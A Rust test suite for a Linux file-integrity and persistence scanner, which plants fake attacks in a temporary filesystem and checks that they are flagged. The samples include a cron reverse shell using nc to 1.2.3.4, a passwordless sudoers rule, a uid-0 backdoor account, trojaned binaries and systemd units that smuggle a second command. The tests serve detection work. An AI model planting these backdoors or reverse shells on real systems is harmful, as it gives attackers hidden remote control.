use super::*;
use std::os::unix::fs::PermissionsExt;

/// A fake system: root/ with /etc and /usr/bin, a dpkg database where
/// package coreutils owns /usr/bin/ls, and a baseline file.
struct Fx {
    _dir: tempfile::TempDir,
    root: PathBuf,
    dpkg: DpkgPaths,
    baseline: PathBuf,
}

const PASSWD: &str = "root:x:0:0:root:/root:/bin/bash\nchris:x:1000:1000::/home/chris:/bin/bash\n";
const GROUP: &str = "root:x:0:\nsudo:x:27:chris\n";
const SHADOW: &str = "root:!:1::::::\nchris:$y$abc:1::::::\n";

impl Fx {
    fn new() -> Self {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("root");
        for d in [
            "etc/sudoers.d",
            "etc/cron.d",
            "etc/systemd/system/multi-user.target.wants",
            "etc/ssh",
            "usr/bin",
            "usr/local/bin",
            "usr/lib/systemd/system",
            "root/.ssh",
            "home/chris/.ssh",
        ] {
            std::fs::create_dir_all(root.join(d)).unwrap();
        }
        std::fs::write(root.join("etc/passwd"), PASSWD).unwrap();
        std::fs::write(root.join("etc/group"), GROUP).unwrap();
        std::fs::write(root.join("etc/shadow"), SHADOW).unwrap();
        std::fs::write(root.join("etc/sudoers"), "root ALL=(ALL) ALL\n").unwrap();
        std::fs::write(root.join("etc/ssh/sshd_config"), "Port 22\n").unwrap();
        std::fs::write(
            root.join("usr/lib/systemd/system/cron.service"),
            "[Service]\n",
        )
        .unwrap();
        let dpkg = DpkgPaths {
            root: root.clone(),
            info_dir: dir.path().join("info"),
            status: dir.path().join("status"),
            diversions: dir.path().join("diversions"),
            log: dir.path().join("dpkg.log"),
            proc_dir: dir.path().join("proc"),
            proc_owner: {
                use std::os::unix::fs::MetadataExt;
                std::fs::metadata(dir.path()).unwrap().uid()
            },
        };
        std::fs::create_dir_all(&dpkg.info_dir).unwrap();
        std::fs::create_dir_all(&dpkg.proc_dir).unwrap();
        std::fs::write(&dpkg.status, "").unwrap();
        std::fs::write(&dpkg.log, "2026-01-01 install coreutils\n").unwrap();
        let fx = Fx {
            baseline: dir.path().join("state/fi_smart.json"),
            _dir: dir,
            root,
            dpkg,
        };
        fx.install("coreutils", "usr/bin/ls", b"ls v1");
        fx.install(
            "cron",
            "usr/lib/systemd/system/cron.service",
            b"[Service]\n",
        );
        fx
    }

    fn p(&self, rel: &str) -> PathBuf {
        self.root.join(rel)
    }

    /// Write a file and record it in <pkg>.md5sums, as dpkg would.
    fn install(&self, pkg: &str, rel: &str, content: &[u8]) {
        std::fs::write(self.p(rel), content).unwrap();
        let md5 = super::super::dpkg::md5_file(&self.p(rel)).unwrap();
        let list = self.dpkg.info_dir.join(format!("{pkg}.md5sums"));
        let mut text = std::fs::read_to_string(&list).unwrap_or_default();
        text = text
            .lines()
            .filter(|l| !l.ends_with(&format!("  {rel}")))
            .map(|l| format!("{l}\n"))
            .collect();
        text.push_str(&format!("{md5}  {rel}\n"));
        std::fs::write(list, text).unwrap();
    }

    /// dpkg ran: its log changes after the last scan.
    fn dpkg_ran(&self) {
        std::thread::sleep(std::time::Duration::from_millis(30));
        let mut t = std::fs::read_to_string(&self.dpkg.log).unwrap();
        t.push_str("2026-01-02 upgrade x\n");
        std::fs::write(&self.dpkg.log, t).unwrap();
    }

    /// A process in the fake /proc, named dpkg, executing `exe`.
    fn fake_proc(&self, pid: &str, exe: &str) {
        let d = self.dpkg.proc_dir.join(pid);
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(d.join("comm"), "dpkg\n").unwrap();
        std::os::unix::fs::symlink(exe, d.join("exe")).unwrap();
    }

    fn scanner(&self) -> SmartScanner {
        SmartScanner::new(
            self.root.clone(),
            self.dpkg.clone(),
            self.baseline.clone(),
            true,
            Vec::new(),
            Vec::new(),
        )
        // What `snap list --all` would show on this fake system.
        .with_snap_list(Box::new(|| {
            Some(
                [("core22", "1234"), ("code", "286"), ("code", "287")]
                    .iter()
                    .map(|(n, r)| (n.to_string(), r.to_string()))
                    .collect(),
            )
        }))
    }
}

/// Coarse kernel timestamps lag the wall clock by up to a tick; space
/// writes out so "changed after the scan" is visible in mtime/ctime.
fn tick() {
    std::thread::sleep(std::time::Duration::from_millis(30));
}

fn summary(ev: &[ThreatEvent]) -> Vec<(ThreatType, ThreatSeverity)> {
    ev.iter()
        .map(|e| (e.threat_type.clone(), e.severity))
        .collect()
}

#[test]
fn clean_system_is_silent_and_baseline_persists() {
    let fx = Fx::new();
    let s = fx.scanner();
    assert!(s.scan().is_empty(), "first run on a clean system");
    assert!(fx.baseline.exists());
    let mode = std::fs::metadata(&fx.baseline)
        .unwrap()
        .permissions()
        .mode();
    assert_eq!(mode & 0o777, 0o600);
    assert!(s.scan().is_empty(), "nothing changed");

    // A fresh scanner (daemon restart) picks the baseline up from disk.
    tick();
    std::fs::write(
        fx.p("etc/sudoers.d/90-evil"),
        "mallory ALL=(ALL) NOPASSWD:ALL\n",
    )
    .unwrap();
    let ev = fx.scanner().scan();
    assert_eq!(
        summary(&ev),
        vec![(ThreatType::PersistenceChange, ThreatSeverity::High)]
    );
    assert!(
        ev[0].description.contains("sudo rules new"),
        "{}",
        ev[0].description
    );
    assert!(ev[0].target.as_deref().unwrap().contains("90-evil ("));
}

#[test]
fn generated_pam_config_is_not_package_territory() {
    let fx = Fx::new();
    std::fs::create_dir_all(fx.p("etc/pam.d")).unwrap();
    std::fs::write(fx.p("etc/pam.d/common-auth"), "auth required pam_unix.so\n").unwrap();
    std::fs::create_dir_all(fx.p("usr/lib/x86_64-linux-gnu/security")).unwrap();
    fx.install(
        "libpam-modules",
        "usr/lib/x86_64-linux-gnu/security/pam_unix.so",
        b"pam",
    );
    let s = fx.scanner();
    assert!(
        s.scan().is_empty(),
        "pam-auth-update output is not an unowned binary"
    );
    tick();
    std::fs::write(
        fx.p("usr/lib/x86_64-linux-gnu/security/pam_unix.so"),
        b"backdoored",
    )
    .unwrap();
    assert_eq!(
        summary(&s.scan()),
        vec![(ThreatType::PackageFileTampered, ThreatSeverity::Critical)]
    );
}

#[test]
fn findings_are_reported_once() {
    let fx = Fx::new();
    let s = fx.scanner();
    s.scan();
    tick();
    std::fs::write(
        fx.p("etc/cron.d/backdoor"),
        "* * * * * root nc -e /bin/sh 1.2.3.4 4444\n",
    )
    .unwrap();
    assert_eq!(s.scan().len(), 1);
    assert!(s.scan().is_empty(), "rebaselined after reporting");
}

#[test]
fn replaced_package_binary_is_critical() {
    let fx = Fx::new();
    let s = fx.scanner();
    s.scan();
    tick();
    std::fs::write(fx.p("usr/bin/ls"), b"trojan").unwrap();
    let ev = s.scan();
    assert_eq!(
        summary(&ev),
        vec![(ThreatType::PackageFileTampered, ThreatSeverity::Critical)]
    );
    assert_eq!(
        ev[0].details.get("package").map(String::as_str),
        Some("coreutils")
    );
}

#[test]
fn apt_upgrade_is_silent() {
    let fx = Fx::new();
    let s = fx.scanner();
    s.scan();
    tick();
    fx.install("coreutils", "usr/bin/ls", b"ls v2");
    fx.install("newpkg", "usr/bin/newtool", b"new tool");
    fx.dpkg_ran();
    assert!(s.scan().is_empty());
}

#[test]
fn matching_checksum_without_a_package_run_is_suspicious() {
    let fx = Fx::new();
    let s = fx.scanner();
    s.scan();
    tick();
    // The attacker rewrites the binary *and* dpkg's md5sums, but dpkg
    // never ran (its log is untouched).
    fx.install("coreutils", "usr/bin/ls", b"trojan with forged md5sums");
    let ev = s.scan();
    assert_eq!(
        summary(&ev),
        vec![(ThreatType::PackageFileTampered, ThreatSeverity::High)]
    );
    assert!(ev[0].description.contains("dpkg database itself"));
}

#[test]
fn unowned_new_binary_is_high_but_softened_during_apt() {
    let fx = Fx::new();
    let s = fx.scanner();
    s.scan();
    tick();
    std::fs::write(fx.p("usr/bin/kworkerd"), b"miner").unwrap();
    assert_eq!(
        summary(&s.scan()),
        vec![(ThreatType::PersistenceChange, ThreatSeverity::High)]
    );
    tick();
    std::fs::write(fx.p("etc/cron.d/pkg-job"), "0 3 * * * root /usr/bin/true\n").unwrap();
    fx.dpkg_ran();
    let ev = s.scan();
    assert_eq!(
        summary(&ev),
        vec![(ThreatType::PersistenceChange, ThreatSeverity::Low)]
    );
    assert!(ev[0].description.contains("during a package install"));
}

#[test]
fn setuid_gained_is_critical() {
    let fx = Fx::new();
    let s = fx.scanner();
    s.scan();
    tick();
    let p = fx.p("usr/bin/ls");
    let mut perm = std::fs::metadata(&p).unwrap().permissions();
    perm.set_mode(0o4755);
    std::fs::set_permissions(&p, perm).unwrap();
    let ev = s.scan();
    assert_eq!(
        summary(&ev),
        vec![(ThreatType::PersistenceChange, ThreatSeverity::Critical)]
    );
    assert!(ev[0].description.contains("setuid"));
}

#[test]
fn ssh_keys_added_and_removed() {
    let fx = Fx::new();
    let keys = fx.p("root/.ssh/authorized_keys");
    std::fs::write(&keys, "ssh-ed25519 AAAAC3mine chris@laptop\n").unwrap();
    let s = fx.scanner();
    s.scan();
    tick();
    std::fs::write(
        &keys,
        "ssh-ed25519 AAAAC3mine chris@laptop\nssh-rsa AAAAB3evil root@kali\n",
    )
    .unwrap();
    let ev = s.scan();
    assert_eq!(
        summary(&ev),
        vec![(ThreatType::PersistenceChange, ThreatSeverity::High)]
    );
    assert!(
        ev[0].description.contains("root@kali"),
        "{}",
        ev[0].description
    );
    assert!(
        !ev[0].description.contains("AAAAB3evil"),
        "never the key itself"
    );
    tick();
    std::fs::write(&keys, "ssh-ed25519 AAAAC3mine chris@laptop\n").unwrap();
    assert_eq!(
        summary(&s.scan()),
        vec![(ThreatType::PersistenceChange, ThreatSeverity::Low)]
    );
}

#[test]
fn path_hijack_in_usr_local() {
    let fx = Fx::new();
    std::fs::write(fx.p("usr/bin/sudo"), b"real sudo").unwrap();
    std::fs::write(fx.p("usr/bin/htop"), b"htop").unwrap();
    fx.install("sudo", "usr/bin/sudo", b"real sudo");
    fx.install("htop", "usr/bin/htop", b"htop");
    let s = fx.scanner();
    s.scan();
    tick();
    std::fs::write(fx.p("usr/local/bin/sudo"), b"#!/bin/sh\ncapture").unwrap();
    std::fs::write(fx.p("usr/local/bin/htop"), b"newer htop").unwrap();
    std::fs::write(fx.p("usr/local/bin/mytool"), b"pip tool").unwrap();
    let mut sev: Vec<ThreatSeverity> = s.scan().iter().map(|e| e.severity).collect();
    sev.sort();
    assert_eq!(
        sev,
        vec![
            ThreatSeverity::Low,
            ThreatSeverity::Medium,
            ThreatSeverity::Critical
        ]
    );
}

#[test]
fn account_backdoor_detected() {
    let fx = Fx::new();
    let s = fx.scanner();
    s.scan();
    tick();
    std::fs::write(
        fx.p("etc/passwd"),
        format!("{PASSWD}toor:x:0:0::/root:/bin/bash\n"),
    )
    .unwrap();
    let ev = s.scan();
    assert_eq!(
        summary(&ev),
        vec![(ThreatType::PersistenceChange, ThreatSeverity::Critical)]
    );
    assert!(ev[0].target.as_deref().unwrap().starts_with("account:toor"));
}

#[test]
fn snapd_units_masks_and_package_unit_links_are_silent() {
    let fx = Fx::new();
    let s = fx.scanner();
    s.scan();
    tick();
    let sys = fx.p("etc/systemd/system");
    std::fs::write(
        sys.join("snap-core22-1234.mount"),
        "[Unit]\nDescription=Mount unit for core22\n[Mount]\n\
         What=/var/lib/snapd/snaps/core22_1234.snap\nWhere=/snap/core22/1234\n\
         Type=squashfs\nOptions=nodev,ro,x-gdu.hide,x-gvfs-hide\n",
    )
    .unwrap();
    std::os::unix::fs::symlink("/dev/null", sys.join("apport.service")).unwrap();
    std::os::unix::fs::symlink(
        "/usr/lib/systemd/system/cron.service",
        sys.join("multi-user.target.wants/cron.service"),
    )
    .unwrap();
    assert!(s.scan().is_empty());
    // A unit pointing at a script nobody installed is not.
    tick();
    std::fs::write(
        fx.p("etc/systemd/system/updater.service"),
        "[Service]\nExecStart=/tmp/x\n",
    )
    .unwrap();
    assert_eq!(
        summary(&s.scan()),
        vec![(ThreatType::PersistenceChange, ThreatSeverity::High)]
    );
}

#[test]
fn snap_refresh_is_silent_but_fake_snap_units_are_not() {
    let fx = Fx::new();
    let sys = fx.p("etc/systemd/system");
    let mount = "[Unit]\nDescription=Mount unit for code, revision 286\n[Mount]\n\
                 What=/var/lib/snapd/snaps/code_286.snap\nWhere=/snap/code/286\nType=squashfs\n\
                 Options=nodev,ro,x-gdu.hide,x-gvfs-hide\nLazyUnmount=yes\n";
    std::fs::write(sys.join("snap-code-286.mount"), mount).unwrap();
    let s = fx.scanner();
    s.scan();
    tick();
    // A refresh: new revision unit, old one removed. Real snapd mounts
    // carry no X-Snappy marker.
    std::fs::write(sys.join("snap-code-287.mount"), mount.replace("286", "287")).unwrap();
    std::fs::remove_file(sys.join("snap-code-286.mount")).unwrap();
    std::fs::write(
        sys.join("snap.certbot.renew.service"),
        "[Unit]\nX-Snappy=yes\n[Service]\nEnvironmentFile=-/etc/environment\n\
         ExecStart=/usr/bin/snap run --timer=\"00:00~24:00/2\" certbot.renew\n",
    )
    .unwrap();
    assert!(s.scan().is_empty());
    // The marker alone does not make a unit snapd's.
    tick();
    for (name, body) in [
        ("snap.evil.service", "[Unit]\nX-Snappy=yes\n[Service]\nExecStart=/tmp/payload\n"),
        (
            "snap.sneaky.service",
            "[Unit]\nX-Snappy=yes\n[Service]\nEnvironment=LD_PRELOAD=/tmp/x.so\nExecStart=/usr/bin/snap run a\n",
        ),
        ("snap-fake-1.mount", "[Mount]\nWhat=/tmp/evil.img\nWhere=/snap/fake/1\n"),
        (
            "var-snap-x.mount",
            "[Mount]\nWhat=/tmp/evil\nWhere=/usr/bin\nX-SnapdOrigin=mount-control\n",
        ),
    ] {
        std::fs::write(sys.join(name), body).unwrap();
    }
    std::fs::write(
        sys.join("var-snap-firefox-common-host\\x2dhunspell.mount"),
        "[Mount]\nWhat=/usr/share/hunspell\nWhere=/var/snap/firefox/common/host-hunspell\n\
         Options=ro,bind\nX-SnapdOrigin=mount-control\n",
    )
    .unwrap();
    let ev = s.scan();
    let mut sev: Vec<ThreatSeverity> = ev.iter().map(|e| e.severity).collect();
    sev.sort();
    assert_eq!(
        sev,
        vec![
            ThreatSeverity::Low, // the real mount-control bind: noted, not trusted
            ThreatSeverity::High,
            ThreatSeverity::High,
            ThreatSeverity::High,
            ThreatSeverity::High,
        ],
        "{ev:#?}"
    );
}

#[test]
fn snap_unit_lookalikes_are_judged_like_any_unit() {
    let d = tempfile::tempdir().unwrap();
    let w = |name: &str, body: &str| {
        let p = d.path().join(name);
        std::fs::write(&p, body).unwrap();
        snapd_unit(&p)
    };
    let img = "[Mount]\nWhat=/var/lib/snapd/snaps/code_286.snap\nWhere=/snap/code/286\n\
               Type=squashfs\nOptions=nodev,ro\n";
    let code = SnapUnit::Image("code".into(), "286".into());
    assert_eq!(w("snap-code-286.mount", img), code);
    // Writable, or with device nodes allowed: not snapd's.
    assert_eq!(
        w("snap-c-1.mount", &img.replace("nodev,ro", "nodev")),
        SnapUnit::No
    );
    assert_eq!(
        w("snap-c-2.mount", &img.replace("nodev,ro", "ro")),
        SnapUnit::No
    );
    // A key snapd never writes.
    assert_eq!(
        w("snap-c-3.mount", &format!("{img}ExecMount=/tmp/x\n")),
        SnapUnit::No
    );
    let svc = "[Unit]\nX-Snappy=yes\n[Service]\nExecStart=/usr/bin/snap run a.b\n\
               ExecStop=/usr/bin/snap run --command=stop a.b\n";
    assert_eq!(w("snap.a.b.service", svc), SnapUnit::Service);
    // Prefixes, other snap run options, another app, duplicate keys.
    for (name, body) in [
        (
            "snap.a.b.service",
            svc.replace("ExecStart=/usr/bin", "ExecStart=@/usr/bin"),
        ),
        (
            "snap.a.b.service",
            svc.replace("ExecStart=/usr/bin", "ExecStart=+/usr/bin"),
        ),
        (
            "snap.a.b.service",
            svc.replace("snap run a.b\n", "snap run --shell a.b\n"),
        ),
        (
            "snap.a.b.service",
            svc.replace("snap run a.b\n", "snap run --strace=-o a.b\n"),
        ),
        (
            "snap.a.b.service",
            svc.replace("snap run a.b\n", "snap run other.app\n"),
        ),
        ("snap.x.y.service", svc.to_string()),
        (
            "snap.a.b.service",
            svc.replace("[Service]\n", "[Service]\nType=simple\nType=forking\n"),
        ),
    ] {
        assert_eq!(w(name, &body), SnapUnit::No, "{body}");
    }
    // A real snapd timer: two OnCalendar lines are fine.
    assert_eq!(
        w(
            "snap.certbot.renew.timer",
            "[Unit]\n# Auto-generated, DO NOT EDIT\nDescription=Timer renew for snap application certbot.renew\n\
             Requires=snap-certbot-6014.mount\nAfter=snap-certbot-6014.mount\nX-Snappy=yes\n\n\
             [Timer]\nUnit=snap.certbot.renew.service\nOnCalendar=*-*-* 09:48\nOnCalendar=*-*-* 18:34\n\n\
             [Install]\nWantedBy=timers.target\n"
        ),
        SnapUnit::Service
    );
    // Options: snapd's set only, and no second Options line.
    assert_eq!(
        w("snap-c-4.mount", &img.replace("nodev,ro", "nodev,ro,suid")),
        SnapUnit::No
    );
    assert_eq!(
        w("snap-c-5.mount", &format!("{img}Options=rw\n")),
        SnapUnit::No
    );
    for extra in [
        "ExecStartPre=/usr/bin/snap run a.b\n",
        "RootDirectory=/tmp/root\n",
        "BindReadOnlyPaths=/tmp:/usr/bin\n",
        "Environment=LD_PRELOAD=/tmp/x.so\n",
    ] {
        assert_eq!(
            w("snap.a.c.service", &format!("{svc}{extra}")),
            SnapUnit::No,
            "{extra}"
        );
    }
    // A continuation line smuggles a second command past a line-based check.
    assert_eq!(
        w(
            "snap.a.d.service",
            "[Unit]\nX-Snappy=yes\n[Service]\nExecStart=/usr/bin/snap run a.b \\\n  ; /tmp/evil\n"
        ),
        SnapUnit::No
    );
    // Only `snap run`, and no `;` separated second command.
    assert_eq!(
        w(
            "snap.a.e.service",
            &svc.replace("snap run a.b", "snap install evil")
        ),
        SnapUnit::No
    );
    assert_eq!(
        w(
            "snap.a.f.service",
            &svc.replace("run a.b", "run a.b ; /tmp/evil")
        ),
        SnapUnit::No
    );
    // What and Where must agree.
    assert_eq!(
        w(
            "snap-a-1.mount",
            &img.replace("/snap/code/286", "/snap/other/1")
        ),
        SnapUnit::No
    );
    // Traversal out of snapd's paths.
    for exe in [
        "/usr/bin/snap/../../../tmp/evil",
        "/usr/lib/snapd/../../../tmp/evil",
    ] {
        let body = format!("[Unit]\nX-Snappy=yes\n[Service]\nExecStart={exe}\n");
        assert_eq!(w("snap.t.service", &body), SnapUnit::No, "{exe}");
    }
    // Real lines, then a payload hidden past the read cap.
    let mut big = String::from("[Unit]\nX-Snappy=yes\n[Service]\nExecStart=/usr/bin/snap run a\n");
    big.push_str(&"# padding\n".repeat(10_000));
    big.push_str("ExecStartPost=/tmp/payload\n");
    assert_eq!(w("snap.big.service", &big), SnapUnit::No);
    // Parallel installs (name_instance) still match.
    assert_eq!(
        w(
            "snap-x-1.mount",
            "[Mount]\nWhat=/var/lib/snapd/snaps/uv_dev_7.snap\nWhere=/snap/uv_dev/7\n\
             Type=squashfs\nOptions=nodev,ro\n"
        ),
        SnapUnit::Image("uv_dev".into(), "7".into())
    );
}

#[test]
fn snap_image_unknown_to_snapd_is_reported_low() {
    let fx = Fx::new();
    let s = fx.scanner();
    s.scan();
    tick();
    std::fs::write(
        fx.p("etc/systemd/system/snap-certbot-9999.mount"),
        "[Mount]\nWhat=/var/lib/snapd/snaps/certbot_9999.snap\nWhere=/snap/certbot/9999\n\
         Type=squashfs\nOptions=nodev,ro\n",
    )
    .unwrap();
    let ev = s.scan();
    assert_eq!(
        summary(&ev),
        vec![(ThreatType::PersistenceChange, ThreatSeverity::Low)]
    );
    assert!(ev[0].description.contains("does not show that revision"));
}

#[test]
fn snap_list_parsing() {
    let out = "Name       Version  Rev    Tracking       Publisher   Notes\n\
               astral-uv  0.13.15  1885   latest/stable  lengau*     classic\n\
               bare       1.0      5      latest/stable  canonical** base\n";
    let set = parse_snap_list(out);
    assert!(set.contains(&("astral-uv".to_string(), "1885".to_string())));
    assert!(set.contains(&("bare".to_string(), "5".to_string())));
    assert_eq!(set.len(), 2);
}

#[test]
fn symlinked_path_hijack_is_critical() {
    let fx = Fx::new();
    std::fs::write(fx.p("usr/bin/sudo"), b"real sudo").unwrap();
    fx.install("sudo", "usr/bin/sudo", b"real sudo");
    std::fs::create_dir_all(fx.p("usr/local/lib")).unwrap();
    std::fs::write(fx.p("usr/local/lib/evil"), b"capture").unwrap();
    let s = fx.scanner();
    s.scan();
    tick();
    std::os::unix::fs::symlink("../lib/evil", fx.p("usr/local/bin/sudo")).unwrap();
    // A harmless alias back to the real command stays silent.
    std::os::unix::fs::symlink("../../bin/ls", fx.p("usr/local/bin/ls")).unwrap();
    fx.dpkg_ran(); // not even a package run softens a hijack
    let ev = s.scan();
    assert_eq!(
        summary(&ev),
        vec![(ThreatType::PersistenceChange, ThreatSeverity::Critical)]
    );
    assert!(ev[0].description.contains("PATH hijack"));
}

#[test]
fn scan_waits_while_dpkg_runs() {
    let fx = Fx::new();
    let s = fx.scanner();
    s.scan();
    tick();
    std::fs::write(fx.p("usr/bin/ls"), b"half-written").unwrap();
    fx.fake_proc("4242", "/usr/bin/dpkg");
    assert!(s.scan().is_empty(), "deferred");
    std::fs::remove_dir_all(fx.dpkg.proc_dir.join("4242")).unwrap();
    assert_eq!(s.scan().len(), 1, "judged once dpkg is gone");
}

#[test]
fn a_program_merely_named_dpkg_does_not_pause_scans() {
    let fx = Fx::new();
    let s = fx.scanner();
    s.scan();
    tick();
    std::fs::write(fx.p("usr/bin/ls"), b"trojan").unwrap();
    fx.fake_proc("4243", "/tmp/dpkg");
    assert_eq!(s.scan().len(), 1);
}

#[test]
fn deferral_is_capped() {
    let fx = Fx::new();
    let s = fx.scanner().with_max_defer(std::time::Duration::ZERO);
    s.scan();
    tick();
    std::fs::write(fx.p("usr/bin/ls"), b"trojan").unwrap();
    fx.fake_proc("4244", "/usr/bin/dpkg");
    // dpkg "runs" past the cap: scan anyway.
    assert_eq!(s.scan().len(), 1);
}

#[test]
fn first_run_audits_what_is_already_there() {
    let fx = Fx::new();
    std::fs::write(fx.p("usr/bin/ls"), b"already trojaned").unwrap();
    std::fs::write(fx.p("usr/bin/dropper"), b"x").unwrap();
    std::fs::write(fx.p("etc/ld.so.preload"), "/lib/libhide.so\n").unwrap();
    let ev = fx.scanner().scan();
    let mut got = summary(&ev);
    got.sort_by_key(|x| x.1);
    assert_eq!(
        got,
        vec![
            (ThreatType::PersistenceChange, ThreatSeverity::Medium),
            (ThreatType::PersistenceChange, ThreatSeverity::High),
            (ThreatType::PackageFileTampered, ThreatSeverity::Critical),
        ]
    );
    // The audit command reports the same without touching the baseline.
    let (f, n) = fx.scanner().audit_now();
    assert_eq!(f.len(), 3);
    assert!(n > 5);
}

#[test]
fn missing_package_file_and_removed_persistence() {
    let fx = Fx::new();
    std::fs::write(fx.p("etc/sudoers.d/old-rule"), "x ALL=(ALL) ALL\n").unwrap();
    let s = fx.scanner();
    s.scan();
    tick();
    std::fs::remove_file(fx.p("usr/bin/ls")).unwrap();
    std::fs::remove_file(fx.p("etc/sudoers.d/old-rule")).unwrap();
    let mut got = summary(&s.scan());
    got.sort_by_key(|x| x.1);
    assert_eq!(
        got,
        vec![
            (ThreatType::PersistenceChange, ThreatSeverity::Low),
            (ThreatType::PackageFileTampered, ThreatSeverity::Medium),
        ]
    );
}

#[test]
fn without_dpkg_binaries_are_not_watched() {
    let fx = Fx::new();
    std::fs::remove_dir_all(&fx.dpkg.info_dir).unwrap();
    let s = fx.scanner();
    s.scan();
    tick();
    std::fs::write(fx.p("usr/bin/ls"), b"rpm update").unwrap();
    assert!(
        s.scan().is_empty(),
        "no package db: binaries are package territory"
    );
    let rules = s.rules(&s.read_accounts());
    assert!(!rules.iter().any(|r| r.category == Category::Binaries));
}

#[test]
fn events_are_capped_with_a_summary() {
    let f = |i: usize| Finding {
        ty: ThreatType::PersistenceChange,
        severity: if i == 0 {
            ThreatSeverity::Critical
        } else {
            ThreatSeverity::Low
        },
        subject: format!("/x/{i}"),
        tag: "t".into(),
        message: "m".into(),
        category: None,
        package: None,
    };
    let ev = to_events((0..MAX_EVENTS + 5).map(f).collect());
    assert_eq!(ev.len(), MAX_EVENTS + 1);
    assert_eq!(ev[0].severity, ThreatSeverity::Critical, "worst first");
    assert!(ev.last().unwrap().description.contains("5 more"));
}

#[test]
fn key_parsing() {
    let k = parse_keys(
        "# comment\n\ncommand=\"/bin/false\" ssh-ed25519 AAAA laptop key\necdsa-sha2-nistp256 BBBB\n",
    );
    assert_eq!(k.len(), 2);
    assert!(k
        .iter()
        .any(|x| x.starts_with("ssh-ed25519 laptop key [") && x.contains("with options")));
    assert!(k
        .iter()
        .any(|x| x.starts_with("ecdsa-sha2-nistp256 (no comment)")));
}

/// Real-system smoke run (not root: shadow and root-only dirs are skipped).
/// AEGIS_FI_SMOKE_BASELINE=/tmp/x.json cargo test --lib real_system -- --ignored --nocapture
#[test]
#[ignore]
fn real_system_smoke() {
    let Ok(base) = std::env::var("AEGIS_FI_SMOKE_BASELINE") else {
        return;
    };
    let s = SmartScanner::new(
        PathBuf::from("/"),
        DpkgPaths::default(),
        PathBuf::from(base),
        true,
        Vec::new(),
        Vec::new(),
    );
    for round in 0..3 {
        let t = std::time::Instant::now();
        let ev = s.scan();
        println!("round {round}: {} events in {:?}", ev.len(), t.elapsed());
        for e in &ev {
            println!("  [{:?}] {} | {}", e.severity, e.threat_type, e.description);
        }
    }
    let st = s.state.lock().unwrap();
    println!("entries: {}", st.baseline.as_ref().unwrap().entries.len());
    // Every real snapd unit must pass the strict check, or the next snap
    // refresh would alert.
    let (mut ok, mut bad) = (0, Vec::new());
    for e in std::fs::read_dir("/etc/systemd/system").unwrap().flatten() {
        let p = e.path();
        if snap_unit_name(&p) && p.is_file() && !p.is_symlink() {
            let u = snapd_unit(&p);
            if s.snapd_trusted(&u) || u == SnapUnit::MountControl {
                ok += 1;
            } else {
                bad.push((p, u));
            }
        }
    }
    println!("snapd units recognised: {ok}, rejected: {bad:?}");
}

#[test]
fn fifo_and_symlink_swaps_do_not_hang_or_leak() {
    let fx = Fx::new();
    let keys = fx.p("home/chris/.ssh/authorized_keys");
    // A FIFO where a file is expected: reading it would block forever.
    nix::unistd::mkfifo(&keys, nix::sys::stat::Mode::from_bits_truncate(0o600)).unwrap();
    assert!(read_text(&keys).is_none());
    assert!(digests(&keys, 0).is_none());
    std::fs::remove_file(&keys).unwrap();
    // A link to a secret: never followed.
    std::os::unix::fs::symlink(fx.p("etc/shadow"), &keys).unwrap();
    assert!(read_text(&keys).is_none());
    let s = fx.scanner();
    s.scan(); // completes
}

#[test]
fn one_rule_cannot_starve_the_others() {
    let fx = Fx::new();
    let s = fx.scanner();
    let rules = vec![
        Rule {
            path: fx.p("etc/cron.d"),
            category: Category::Scheduler,
            dir: true,
        },
        Rule {
            path: fx.p("usr/bin"),
            category: Category::Binaries,
            dir: true,
        },
    ];
    for i in 0..30 {
        std::fs::write(fx.p(&format!("etc/cron.d/junk{i}")), "x").unwrap();
    }
    let all = s.collect_capped(&rules, 10);
    let cron = all
        .keys()
        .filter(|p| p.starts_with(fx.p("etc/cron.d")))
        .count();
    assert_eq!(cron, 10, "the flooded rule stops at its own budget");
    assert!(
        all.contains_key(&fx.p("usr/bin/ls")),
        "the next rule still runs"
    );
}
